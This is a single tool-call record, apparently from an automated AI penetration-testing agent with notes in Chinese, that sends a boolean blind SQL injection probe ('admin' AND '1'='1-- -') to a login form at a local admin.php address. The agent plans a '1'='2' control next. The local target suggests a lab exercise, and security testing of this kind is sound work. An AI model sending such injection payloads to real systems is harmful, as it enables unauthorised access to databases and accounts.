# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送布尔盲注 true payload 对照失败基线

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 与基线一致则发 '1'='2 对照","directly_call_identifier":"boolean_true_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' AND '1'='1-- -\u0026password=x123","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/admin.php"},"human_readable_thought":"发送布尔盲注 true payload 对照失败基线","identifier":"boolean_true_probe","next_movements":[{"content":"发送布尔盲注对照对 '1'='1 / '1'='2 并与失败基线比较差异","id":"boolean_blind_probe","op":"add"}]}
```

